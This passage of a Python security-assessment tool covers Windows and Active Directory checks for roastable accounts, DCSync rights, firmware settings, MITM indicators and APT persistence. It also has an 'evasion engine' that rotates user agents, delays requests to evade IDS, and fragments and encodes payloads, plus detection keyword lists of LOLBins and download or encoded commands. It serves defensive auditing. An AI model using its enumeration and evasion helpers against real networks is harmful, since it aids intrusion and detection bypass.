        out("    Checking for accounts with DONT_REQ_PREAUTH...", C.Y)
        
        try:
            result = subprocess.run(['powershell', '-Command',
                "Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth | "
                "Select-Object Name | Format-Table -AutoSize"],
                capture_output=True, text=True, timeout=15)
            
            if result.stdout.strip() and '----' in result.stdout:
                out(f"    [+] AS-REP Roastable accounts (no pre-auth):", C.R + C.BOLD)
                lines = [l for l in result.stdout.split('\n') if l.strip() and '----' not in l and 'Name' not in l]
                for line in lines[:10]:
                    out(f"        {line.strip()}", C.R)
                    vulns.append(('AS-REP Roastable', line.strip()[:50]))
            else:
                out(f"    [-] No AS-REP roastable accounts found", C.G)
        except:
            out(f"    [-] Cannot query AD", C.Y)

    # 4. DCSync Vulnerability
    if choice in ['4', '6']:
        out(f"\n  [4] DCSync Vulnerability Check:", C.CY)
        out("    Checking for DCSync rights (DS-Replication-Get-Changes)...", C.Y)
        
        try:
            result = subprocess.run(['powershell', '-Command',
                "Get-ObjectAcl -DistinguishedName (Get-ADDomain).DistinguishedName | "
                "Where-Object {$_.ActiveDirectoryRights -match 'Replication'} | "
                "Select-Object IdentityReference, ActiveDirectoryRights"],
                capture_output=True, text=True, timeout=15)
            
            if 'Replication' in result.stdout:
                out(f"    [+] DCSync-capable principals found:", C.R + C.BOLD)
                for line in result.stdout.split('\n')[:10]:
                    if 'Replication' in line:
                        out(f"        {line.strip()}", C.R)
                        vulns.append(('DCSync Capable', line.strip()[:50]))
                out(f"\n    CRITICAL: DCSync allows dumping ALL password hashes!", C.R + C.BOLD)
            else:
                out(f"    [-] No DCSync rights found or module unavailable", C.G)
        except:
            out(f"    [-] Cannot check DCSync rights", C.Y)

    # 5. ACL Abuse
    if choice in ['5', '6']:
        out(f"\n  [5] ACL Abuse Paths:", C.CY)
        
        # Check for dangerous group memberships
        try:
            result = subprocess.run(['whoami', '/groups'], capture_output=True, text=True, timeout=10)
            dangerous_groups = {
                'Domain Admins': 'Full domain control',
                'Enterprise Admins': 'Forest-wide control',
                'Account Operators': 'Can modify accounts',
                'Backup Operators': 'Can backup DC (DCSync)',
                'DNS Admins': 'Can inject DLL into DNS service',
                'Print Operators': 'Can load drivers on DC',
                'Schema Admins': 'Can modify AD schema',
            }
            
            for group, impact in dangerous_groups.items():
                if group.lower() in result.stdout.lower():
                    out(f"    [+] Member of: {group} — {impact}", C.R + C.BOLD)
                    vulns.append(('Dangerous Group', f'{group}: {impact}'))
        except:
            pass

        # Check for unconstrained delegation
        out(f"\n    Unconstrained Delegation Check:", C.CY)
        try:
            result = subprocess.run(['powershell', '-Command',
                "Get-ADComputer -Filter {TrustedForDelegation -eq $true} | Select-Object Name, DNSHostName"],
                capture_output=True, text=True, timeout=15)
            if result.stdout.strip() and '----' in result.stdout:
                out(f"    [+] Unconstrained delegation found (printer bug exploitable):", C.R)
                vulns.append(('Unconstrained Delegation', 'DC or server'))
            else:
                out(f"    [-] No unconstrained delegation found", C.G)
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  AD ATTACK PATH RESULTS", C.BOLD + C.CY)
    out(f"  Attack paths: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Attack Chain:", C.R + C.BOLD)
        for i, (vtype, detail) in enumerate(vulns[:8]):
            out(f"    {i+1}. [{vtype}] {detail}", C.R)
        out(f"\n  Critical Paths:", C.Y)
        out(f"  1. Kerberoast -> Crack hash -> Domain Admin", C.W, indent=4)
        out(f"  2. AS-REP Roast -> Crack hash -> User access", C.W, indent=4)
        out(f"  3. DCSync -> Dump hashes -> Full domain compromise", C.W, indent=4)
        out(f"  4. Unconstrained Delegation -> Printer bug -> DC takeover", C.W, indent=4)

    Report.score("AD Attack Path", max(0, 100 - len(vulns) * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 73: FIRMWARE / BIOS ANALYSIS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_firmware_analysis():
    """Analyze system firmware/BIOS/UEFI for security vulnerabilities"""
    header("MODULE 73 — FIRMWARE / BIOS ANALYSIS")
    out("[!] Analyzing system firmware security configuration\n", C.Y)
    vulns = []

    # 1. BIOS/UEFI Information
    out("  [1] BIOS/UEFI Information:", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command',
            'Get-CimInstance -ClassName Win32_BIOS | Select-Object Manufacturer, SMBIOSBIOSVersion, ReleaseDate, SerialNumber | Format-List'],
            capture_output=True, text=True, timeout=10)
        if result.stdout:
            for line in result.stdout.strip().split('\n'):
                line = line.strip()
                if line and ':' in line:
                    out(f"    {line}", C.W)
    except:
        pass

    # Check Secure Boot
    out(f"\n  [2] Secure Boot Status:", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command', 'Confirm-SecureBootUEFI'],
                               capture_output=True, text=True, timeout=10)
        if 'true' in result.stdout.lower():
            out(f"    [+] Secure Boot: ENABLED", C.G)
        elif 'false' in result.stdout.lower():
            out(f"    [+] Secure Boot: DISABLED — Bootkit possible!", C.R + C.BOLD)
            vulns.append(('Secure Boot Off', 'Bootkit installation possible'))
        else:
            out(f"    [!] Cannot determine (not UEFI or restricted)", C.Y)
    except:
        out(f"    [!] Cannot check Secure Boot", C.Y)

    # 3. TPM Status
    out(f"\n  [3] TPM (Trusted Platform Module):", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command',
            'Get-CimInstance -Namespace root/cimv2/Security/MicrosoftTpm -ClassName Win32_Tpm | Select-Object IsActivated_InitialValue, IsEnabled_InitialValue, SpecVersion'],
            capture_output=True, text=True, timeout=10)
        if 'True' in result.stdout:
            out(f"    [+] TPM: Present and enabled", C.G)
            if '2.0' in result.stdout:
                out(f"    [+] TPM Version: 2.0", C.G)
            elif '1.2' in result.stdout:
                out(f"    [+] TPM Version: 1.2 (outdated)", C.Y)
                vulns.append(('TPM 1.2', 'Outdated TPM version'))
        else:
            out(f"    [+] TPM: NOT PRESENT or DISABLED!", C.R + C.BOLD)
            vulns.append(('No TPM', 'BitLocker bypass possible'))
    except:
        out(f"    [!] Cannot check TPM", C.Y)

    # 4. BitLocker Status
    out(f"\n  [4] BitLocker Encryption:", C.CY)
    try:
        result = subprocess.run(['manage-bde', '-status'],
                               capture_output=True, text=True, timeout=10)
        if 'Fully Encrypted' in result.stdout:
            out(f"    [+] BitLocker: Fully Encrypted", C.G)
        elif 'Encryption in Progress' in result.stdout:
            out(f"    [+] BitLocker: Encrypting...", C.Y)
        elif 'Fully Decrypted' in result.stdout or 'Protection Off' in result.stdout:
            out(f"    [+] BitLocker: NOT ENCRYPTED!", C.R + C.BOLD)
            vulns.append(('No BitLocker', 'Disk not encrypted'))
        else:
            out(f"    [!] BitLocker status unknown", C.Y)
            
        # Check for recovery key in AD
        if 'Key Protectors' in result.stdout:
            for line in result.stdout.split('\n'):
                if 'Recovery Password' in line or 'Numerical Password' in line:
                    out(f"    [+] Recovery key type: {line.strip()}", C.W)
    except:
        out(f"    [-] manage-bde not available", C.DIM)

    # 5. UEFI Firmware Updates
    out(f"\n  [5] Firmware Update Status:", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command',
            'Get-CimInstance -Namespace root/wmi -ClassName MSSystemInformation_SystemFirmwareVersion 2>$null | Format-List'],
            capture_output=True, text=True, timeout=10)
        if result.stdout.strip():
            out(f"    Firmware info:", C.W)
            for line in result.stdout.strip().split('\n')[:5]:
                out(f"      {line.strip()}", C.DIM)
        else:
            out(f"    [!] Cannot retrieve firmware version", C.Y)
    except:
        pass

    # 6. DMA Protection
    out(f"\n  [6] DMA Protection:", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command',
            'Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root/Microsoft/Windows/DeviceGuard 2>$null'],
            capture_output=True, text=True, timeout=10)
        
        checks = ['KernelDmaProtection', 'VirtualizationBasedSecurityStatus',
                  'SecurityServicesRunning']
        for check in checks:
            if check in result.stdout:
                out(f"    [+] {check}: Found", C.G)
        
        if 'KernelDmaProtection' not in result.stdout:
            out(f"    [+] DMA Protection: NOT ENABLED — DMA attack possible!", C.R)
            vulns.append(('No DMA Protection', 'Thunderbolt/FireWire DMA attack'))
    except:
        out(f"    [!] Cannot check DMA protection", C.Y)

    # 7. Boot Configuration
    out(f"\n  [7] Boot Configuration:", C.CY)
    try:
        result = subprocess.run(['bcdedit', '/enum', '{current}'],
                               capture_output=True, text=True, timeout=10)
        boot_config = result.stdout
        
        # Check for test signing
        if 'testsigning' in boot_config.lower() or 'Yes' in boot_config:
            out(f"    [+] TEST SIGNING ENABLED — Unsigned drivers loadable!", C.R + C.BOLD)
            vulns.append(('Test Signing', 'Unsigned drivers allowed'))
        
        # Check for debug mode
        if 'debug' in boot_config.lower():
            out(f"    [+] DEBUG MODE — Kernel debugging enabled!", C.R)
            vulns.append(('Debug Mode', 'Kernel debug enabled'))
        
        # Check integrity checks
        if 'nointegritychecks' in boot_config.lower():
            out(f"    [+] INTEGRITY CHECKS DISABLED!", C.R + C.BOLD)
            vulns.append(('No Integrity Checks', 'Boot policy disabled'))
    except:
        pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  FIRMWARE SECURITY RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Critical Attack Paths:", C.R + C.BOLD)
        out(f"  1. No Secure Boot + No BitLocker = Evil Maid attack", C.W, indent=4)
        out(f"  2. No TPM + DMA access = Direct memory read", C.W, indent=4)
        out(f"  3. Test signing + debug mode = Kernel rootkit", C.W, indent=4)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Enable Secure Boot in BIOS", C.W, indent=4)
        out(f"  2. Enable BitLocker with TPM", C.W, indent=4)
        out(f"  3. Disable test signing: bcdedit /set testsigning off", C.W, indent=4)
        out(f"  4. Update firmware to latest version", C.W, indent=4)

    Report.score("Firmware Security", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 74: MITM DETECTION & PREVENTION (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_mitm_detect():
    """Detect and analyze Man-in-the-Middle attacks on current network"""
    header("MODULE 74 — MITM DETECTION & PREVENTION")
    out("[!] Scanning for active MITM attacks on your network\n", C.Y)
    vulns = []

    # 1. ARP Table Analysis
    out("  [1] ARP Table Analysis:", C.CY)
    try:
        result = subprocess.run(['arp', '-a'], capture_output=True, text=True, timeout=10)
        arp_entries = result.stdout.strip().split('\n')
        
        mac_to_ip = {}
        ip_to_mac = {}
        
        for line in arp_entries:
            line = line.strip()
            parts = line.split()
            if len(parts) >= 2 and '-' in parts[1]:
                ip = parts[0]
                mac = parts[1].lower()
                
                if mac in mac_to_ip:
                    mac_to_ip[mac].append(ip)
                else:
                    mac_to_ip[mac] = [ip]
                ip_to_mac[ip] = mac
        
        # Check for MAC duplication (same MAC, different IPs = ARP spoofing)
        for mac, ips in mac_to_ip.items():
            if len(ips) > 1:
                # Filter out broadcast/multicast
                real_ips = [ip for ip in ips if not ip.endswith('.255')]
                if len(real_ips) > 1:
                    out(f"    [+] ARP SPOOFING DETECTED!", C.R + C.BOLD)
                    out(f"        MAC {mac} claims multiple IPs:", C.R)
                    for ip in real_ips:
                        out(f"          {ip}", C.R)
                    vulns.append(('ARP Spoofing', f'MAC {mac} -> {real_ips}'))
        
        if not vulns:
            out(f"    [-] No ARP spoofing detected", C.G)
        
        # Show gateway info
        out(f"\n    Gateway MAC mappings:", C.W)
        for ip, mac in list(ip_to_mac.items())[:5]:
            out(f"      {ip:<18} -> {mac}", C.DIM)
    except:
        pass

    # 2. DNS Hijack Detection
    out(f"\n  [2] DNS Hijack Detection:", C.CY)
    dns_tests = [
        ('google.com', ['142.250.', '172.217.', '216.58.']),
        ('microsoft.com', ['20.70.', '20.236.', '13.107.']),
        ('cloudflare.com', ['104.16.', '172.64.']),
    ]
    
    for domain, expected_prefixes in dns_tests:
        try:
            resolved = socket.getaddrinfo(domain, 80)
            ip = resolved[0][4][0]
            
            if any(ip.startswith(p) for p in expected_prefixes):
                out(f"    [-] {domain} -> {ip} (legitimate)", C.G)
            else:
                out(f"    [+] {domain} -> {ip} (SUSPICIOUS — possible DNS hijack!)", C.R + C.BOLD)
                vulns.append(('DNS Hijack', f'{domain} -> {ip}'))
        except:
            pass

    # 3. SSL Certificate Verification
    out(f"\n  [3] SSL Certificate Check (MITM proxy detection):", C.CY)
    ssl_targets = ['google.com', 'github.com', 'microsoft.com']
    
    for target in ssl_targets:
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((target, 443), timeout=10) as sock:
                with ctx.wrap_socket(sock, server_hostname=target) as ssock:
                    cert = ssock.getpeercert()
                    issuer = dict(x[0] for x in cert['issuer'])
                    issuer_org = issuer.get('organizationName', 'Unknown')
                    issuer_cn = issuer.get('commonName', 'Unknown')
                    
                    trusted_cas = ['Google Trust', 'DigiCert', 'GlobalSign', 'Let\'s Encrypt',
                                  'Comodo', 'Sectigo', 'Microsoft', 'Amazon', 'Cloudflare']
                    
                    if any(t.lower() in issuer_org.lower() for t in trusted_cas):
                        out(f"    [-] {target}: {issuer_org} (legitimate)", C.G)
                    else:
                        out(f"    [+] {target}: {issuer_org}/{issuer_cn} — POSSIBLE MITM PROXY!", C.R + C.BOLD)
                        vulns.append(('SSL MITM', f'{target} cert by {issuer_org}'))
        except Exception as e:
            out(f"    [!] {target}: {str(e)[:50]}", C.Y)

    # 4. DHCP Server Analysis
    out(f"\n  [4] Rogue DHCP Detection:", C.CY)
    try:
        result = subprocess.run(['ipconfig', '/all'], capture_output=True, text=True, timeout=10)
        dhcp_lines = [l.strip() for l in result.stdout.split('\n') if 'DHCP Server' in l]
        
        if dhcp_lines:
            for line in dhcp_lines:
                dhcp_server = line.split(':')[-1].strip()
                out(f"    DHCP Server: {dhcp_server}", C.W)
                # Check if DHCP server matches gateway
                gateway_lines = [l.strip() for l in result.stdout.split('\n') if 'Default Gateway' in l]
                for gw_line in gateway_lines:
                    gw = gw_line.split(':')[-1].strip()
                    if gw and dhcp_server != gw:
                        out(f"    [+] WARNING: DHCP ({dhcp_server}) != Gateway ({gw})", C.Y)
                        vulns.append(('DHCP Mismatch', f'DHCP:{dhcp_server} GW:{gw}'))
        else:
            out(f"    [-] No DHCP info found", C.DIM)
    except:
        pass

    # 5. Network Interface Analysis
    out(f"\n  [5] Network Interface Analysis:", C.CY)
    try:
        result = subprocess.run(['ipconfig', '/all'], capture_output=True, text=True, timeout=10)
        
        # Check for promiscuous mode indicators
        if 'Promiscuous' in result.stdout or '0.0.0.0' in result.stdout:
            out(f"    [+] Promiscuous mode detected!", C.R)
        
        # Check for VPN/tunnel interfaces (possible MITM)
        suspicious_interfaces = ['TAP-Windows', 'OpenVPN', 'WireGuard', 'SoftEther',
                                'Hamachi', 'ZeroTier', 'Tunnel']
        for iface in suspicious_interfaces:
            if iface.lower() in result.stdout.lower():
                out(f"    [+] VPN/Tunnel interface: {iface}", C.Y)
    except:
        pass

    # 6. Proxy Detection
    out(f"\n  [6] Proxy/WPAD Detection:", C.CY)
    try:
        result = subprocess.run(['netsh', 'winhttp', 'show', 'proxy'],
                               capture_output=True, text=True, timeout=10)
        if 'no proxy' not in result.stdout.lower() and result.stdout.strip():
            out(f"    [+] HTTP Proxy configured:", C.Y)
            for line in result.stdout.split('\n'):
                if 'server' in line.lower() or 'proxy' in line.lower():
                    out(f"        {line.strip()}", C.W)
                    if 'proxy' in line.lower():
                        vulns.append(('Proxy Configured', line.strip()[:50]))
        
        # Check WPAD
        try:
            wpad_ip = socket.getaddrinfo('wpad', 80)
            out(f"    [+] WPAD resolves to: {wpad_ip[0][4][0]}", C.Y)
        except:
            out(f"    [-] WPAD does not resolve (safe)", C.G)
    except:
        pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  MITM DETECTION RESULTS", C.BOLD + C.CY)
    out(f"  MITM Indicators: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  ACTIVE MITM INDICATORS:", C.R + C.BOLD)
        for vtype, detail in vulns:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Immediate Actions:", C.Y)
        out(f"  1. Disconnect from current network", C.W, indent=4)
        out(f"  2. Use VPN for encrypted traffic", C.W, indent=4)
        out(f"  3. Switch to HTTPS-only (use HSTS)", C.W, indent=4)
        out(f"  4. Report to network administrator", C.W, indent=4)
    else:
        out(f"\n  [+] No active MITM attacks detected", C.G + C.BOLD)

    Report.score("MITM Detection", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 75: APT HUNTER — Advanced Persistent Threat (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_apt_hunter():
    """Full system compromise assessment — hunt for Advanced Persistent Threats"""
    header("MODULE 75 — APT HUNTER")
    print(skull_art())
    breach_alert("CRITICAL")
    out("  ☠  ADVANCED PERSISTENT THREAT — FULL SYSTEM COMPROMISE ASSESSMENT", C.R + C.BOLD)
    out("[!] Deep forensic analysis for APT indicators\n", C.Y)
    dark_scan_effect("[*] Initiating deep system sweep for APT artifacts...")
    
    vulns = []
    timeline = []

    # 1. Living-off-the-Land Binary (LOLBin) Detection
    out("  [1] LOLBin Activity Detection:", C.CY)
    lolbins = [
        'certutil.exe', 'bitsadmin.exe', 'mshta.exe', 'wscript.exe',
        'cscript.exe', 'regsvr32.exe', 'rundll32.exe', 'msiexec.exe',
        'wmic.exe', 'cmstp.exe', 'installutil.exe', 'regasm.exe',
        'regsvcs.exe', 'ieexec.exe', 'scriptrunner.exe',
    ]
    
    try:
        result = subprocess.run(['tasklist', '/FO', 'CSV', '/NH'],
                               capture_output=True, text=True, timeout=10)
        running = result.stdout.lower()
        
        for bin_name in lolbins:
            if bin_name.lower() in running:
                out(f"    [+] ACTIVE LOLBin: {bin_name}", C.R)
                vulns.append(('LOLBin Active', bin_name))
                timeline.append(('NOW', f'{bin_name} running'))
    except:
        pass

    # 2. Scheduled Task Analysis
    out(f"\n  [2] Suspicious Scheduled Tasks:", C.CY)
    try:
        result = subprocess.run(['schtasks', '/query', '/FO', 'CSV', '/NH'],
                               capture_output=True, text=True, timeout=15)
        tasks = result.stdout.strip().split('\n')
        
        suspicious_keywords = ['powershell', 'cmd', 'wscript', 'cscript', 'mshta',
                              'certutil', 'bitsadmin', 'base64', 'download', 'invoke',
                              'bypass', 'hidden', 'encoded', 'http', 'ftp']
        
        for task in tasks:
            task_lower = task.lower()
            for keyword in suspicious_keywords:
                if keyword in task_lower:
                    task_name = task.split(',')[0].strip('"') if ',' in task else task[:50]
                    out(f"    [+] Suspicious task: {task_name}", C.R)
                    out(f"        Contains: {keyword}", C.Y)
                    vulns.append(('Malicious Task', f'{task_name} [{keyword}]'))
                    break
    except:
        pass

    # 3. WMI Persistence Detection
    out(f"\n  [3] WMI Event Subscription (Persistence):", C.CY)
    try:
        result = subprocess.run(['powershell', '-Command',
            'Get-WmiObject -Namespace root/subscription -Class __EventFilter 2>$null'],
            capture_output=True, text=True, timeout=10)
        if result.stdout.strip() and 'Query' in result.stdout:
            out(f"    [+] WMI Event Filters found (persistence mechanism):", C.R + C.BOLD)
            for line in result.stdout.split('\n')[:5]:
                if line.strip():
                    out(f"        {line.strip()}", C.R)
            vulns.append(('WMI Persistence', 'Event filter detected'))
        else:
            out(f"    [-] No WMI event filters found", C.G)
    except:
        out(f"    [-] Cannot query WMI", C.DIM)

    # 4. DLL Hijack Detection
    out(f"\n  [4] DLL Search Order Hijack:", C.CY)
    hijack_paths = [
        (os.path.expanduser('~\\AppData\\Local\\Temp'), 'Temp dir DLLs'),
        (os.path.expanduser('~\\AppData\\Local'), 'Local AppData DLLs'),
    ]
    
    for dir_path, desc in hijack_paths:
        if os.path.isdir(dir_path):
            try:
                dlls = [f for f in os.listdir(dir_path) if f.lower().endswith('.dll')]
                if dlls:
                    out(f"    [+] DLLs in {desc}: {len(dlls)}", C.Y)
                    for dll in dlls[:5]:
                        out(f"        {dll}", C.W)
                        vulns.append(('DLL in Temp', dll))
            except:
                pass

    # 5. Registry Run Keys Deep Analysis
    out(f"\n  [5] Deep Registry Persistence Analysis:", C.CY)
    persistence_keys = [
        ('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'User Run'),
        ('HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'Machine Run'),
        ('HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce', 'RunOnce'),
        ('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce', 'User RunOnce'),
        ('HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon', 'Winlogon'),
        ('HKLM\\SYSTEM\\CurrentControlSet\\Services', 'Services'),
    ]
    
    for reg_path, desc in persistence_keys:
        try:
            result = subprocess.run(['reg', 'query', reg_path],
                                   capture_output=True, text=True, timeout=5)
            suspicious = ['powershell', 'cmd', 'wscript', 'http', 'ftp', 'base64',
                         'download', 'invoke', 'bypass', 'hidden', 'temp', 'appdata']
            for line in result.stdout.split('\n'):
                line_lower = line.lower()
                for keyword in suspicious:
                    if keyword in line_lower:
                        out(f"    [+] [{desc}] Suspicious: {line.strip()[:70]}", C.R)
                        vulns.append(('Registry Persistence', f'{desc}: {keyword}'))
                        break
        except:
            pass

    # 6. Network IOC Correlation
    out(f"\n  [6] Network IOC Correlation:", C.CY)
    apt_ips = [
        ('185.220.101.', 'Tor Exit Node'),
        ('91.219.236.', 'Known APT C2'),
        ('45.33.32.', 'Scan/Recon source'),
    ]
    
    try:
        result = subprocess.run(['netstat', '-ano'], capture_output=True, text=True, timeout=10)
        for prefix, desc in apt_ips:
            if prefix in result.stdout:
                out(f"    [+] APT IOC IP: {prefix}* ({desc})", C.R + C.BOLD)
                vulns.append(('APT IOC', f'{prefix}* — {desc}'))
                
        # Check for unusual outbound connections
        outbound = {}
        for line in result.stdout.split('\n'):
            if 'ESTABLISHED' in line:
                parts = line.split()
                if len(parts) >= 3:
                    remote = parts[2]
                    port = remote.split(':')[-1] if ':' in remote else ''
                    if port.isdigit():
                        p = int(port)
                        if p not in [80, 443, 53] and p > 1024:
                            outbound[remote] = outbound.get(remote, 0) + 1
        
        if outbound:
            out(f"    Unusual outbound connections:", C.Y)
            for addr, count in sorted(outbound.items(), key=lambda x: -x[1])[:5]:
                out(f"      {addr} ({count} connections)", C.W)
    except:
        pass

    # 7. Timeline Reconstruction
    out(f"\n  [7] APT Timeline:", C.CY)
    # Check recently modified system files
    system_dirs = [
        os.path.expandvars('%SystemRoot%\\System32'),
        os.path.expanduser('~\\AppData\\Local\\Temp'),
    ]
    
    recent_suspicious = []
    for sys_dir in system_dirs:
        if os.path.isdir(sys_dir):
            try:
                now = time.time()
                for f in os.listdir(sys_dir):
                    try:
                        fp = os.path.join(sys_dir, f)
                        mtime = os.path.getmtime(fp)
                        if now - mtime < 86400:  # Last 24 hours
                            if f.lower().endswith(('.exe', '.dll', '.ps1', '.bat', '.vbs')):
                                recent_suspicious.append((f, mtime))
                    except:
                        pass
            except:
                pass
    
    if recent_suspicious:
        recent_suspicious.sort(key=lambda x: x[1], reverse=True)
        out(f"    Recently modified executables (last 24h):", C.Y)
        for fname, mtime in recent_suspicious[:10]:
            date_str = datetime.fromtimestamp(mtime).strftime('%Y-%m-%d %H:%M')
            out(f"      [{date_str}] {fname}", C.W)
            timeline.append((date_str, fname))
    else:
        out(f"    [-] No recent suspicious executables", C.G)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  APT HUNTER RESULTS", C.BOLD + C.CY)
    out(f"  Threat Indicators: {len(vulns)}", C.R if vulns else C.G)
    
    # Threat level assessment
    if len(vulns) >= 5:
        out(f"\n  ╔════════════════════════════════════════╗", C.R + C.BOLD)
        out(f"  ║  THREAT LEVEL: CRITICAL               ║", C.R + C.BOLD)
        out(f"  ║  SYSTEM LIKELY COMPROMISED            ║", C.R + C.BOLD)
        out(f"  ╚════════════════════════════════════════╝", C.R + C.BOLD)
    elif len(vulns) >= 2:
        out(f"\n  THREAT LEVEL: HIGH — Further investigation needed", C.Y + C.BOLD)
    else:
        out(f"\n  THREAT LEVEL: LOW — No strong APT indicators", C.G + C.BOLD)
    
    if vulns:
        out(f"\n  Indicators:", C.R)
        for vtype, detail in vulns[:15]:
            out(f"    - [{vtype}] {detail}", C.R)
        
        if timeline:
            out(f"\n  Timeline:", C.Y)
            for date, event in timeline[:10]:
                out(f"    [{date}] {event}", C.W)
        
        out(f"\n  Incident Response:", C.Y)
        out(f"  1. ISOLATE system from network IMMEDIATELY", C.W, indent=4)
        out(f"  2. Capture full memory dump (FTK Imager/DumpIt)", C.W, indent=4)
        out(f"  3. Image all disks for forensic analysis", C.W, indent=4)
        out(f"  4. Collect all logs (Event Log, Sysmon, firewall)", C.W, indent=4)
        out(f"  5. Engage professional incident response team", C.W, indent=4)

    Report.score("APT Assessment", max(0, 100 - len(vulns) * 8))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# EVASION ENGINE — Anti-Detection Utilities
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edge/120.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0) AppleWebKit/605.1.15 Mobile/15E148",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
    "curl/8.4.0", "python-requests/2.31.0",
    "Wget/1.21.4", "Nmap Scripting Engine",
    "sqlmap/1.7.12#stable", "Nikto/2.5.0",
]

def random_ua():
    return random.choice(USER_AGENTS)

def timed_request(method, url, delay_range=(0.5, 2.0), **kwargs):
    """HTTP request with random delay to evade timing-based IDS"""
    delay = random.uniform(*delay_range)
    time.sleep(delay)
    if 'headers' not in kwargs:
        kwargs['headers'] = {}
    kwargs['headers']['User-Agent'] = random_ua()
    kwargs['timeout'] = kwargs.get('timeout', 10)
    return requests.request(method, url, **kwargs)

def chunked_payload(payload, chunk_size=8):
    """Split payload into chunks for fragmented delivery"""
    return [payload[i:i+chunk_size] for i in range(0, len(payload), chunk_size)]

def encode_payload(payload, encoding="url"):
    """Multi-encoding payload obfuscation"""
    encodings = {
        "url": lambda p: requests.utils.quote(p),
        "base64": lambda p: base64.b64encode(p.encode()).decode(),
        "hex": lambda p: p.encode().hex(),
        "double_url": lambda p: requests.utils.quote(requests.utils.quote(p)),
        "unicode": lambda p: ''.join(f'\\u{ord(c):04x}' for c in p),
    }
    return encodings.get(encoding, encodings["url"])(payload)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CHAIN ATTACK DETECTOR — Auto-combine findings into attack paths
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def chain_attack_detector(target):
    """Analyze all findings and detect attack chains — combine vulns into kill chains"""
    header("ATTACK CHAIN ANALYZER — KILL CHAIN DETECTION")
    breach_alert("HIGH")
    out(f"  ☠  Target: {target}", C.R)
    dark_scan_effect(f"[*] Correlating {len(Report.data['findings'])} findings into attack chains...")

    findings = Report.data["findings"]
    chains = []

    # Extract key data from findings
    open_ports = [f for f in findings if f["module"] == "Port Scan" and "port_" in f["key"]]
    ssl_issues = [f for f in findings if f["module"] == "SSL"]
    web_issues = [f for f in findings if any(m in f["module"] for m in ["HTTP", "WAF", "CORS", "XSS", "SQL"])]
    recon_issues = [f for f in findings if f["module"] in ["IP Intel", "Subdomain", "DNS"]]

    # Chain 1: Recon → Exploit → Access
    if open_ports and web_issues:
        risky = [p for p in open_ports if "RISK" in p.get("value", "")]
        if risky:
            chains.append({
                "name": "RECON → EXPLOIT → ACCESS",
                "level": "CRITICAL",
                "color": C.R,
                "steps": [
                    "1. Port scan reveals exposed services",
                    "2. Web vulnerabilities detected on open ports",
                    "3. Chain: Network recon → Web exploit → System access",
                    "4. Impact: Full system compromise possible"
                ],
                "mitigation": "Close unnecessary ports, patch web apps, implement WAF"
            })

    # Chain 2: SSL Weakness → MITM → Data Theft
    if ssl_issues:
        weak_ssl = [s for s in ssl_issues if any(k in s["key"].lower() for k in ["protocol", "cipher", "expired", "self"])]
        if weak_ssl:
            chains.append({
                "name": "SSL WEAKNESS → MITM → DATA THEFT",
                "level": "HIGH",
                "color": C.R,
                "steps": [
                    "1. SSL/TLS misconfigurations detected",
                    "2. MITM attack possible via weak ciphers/protocols",
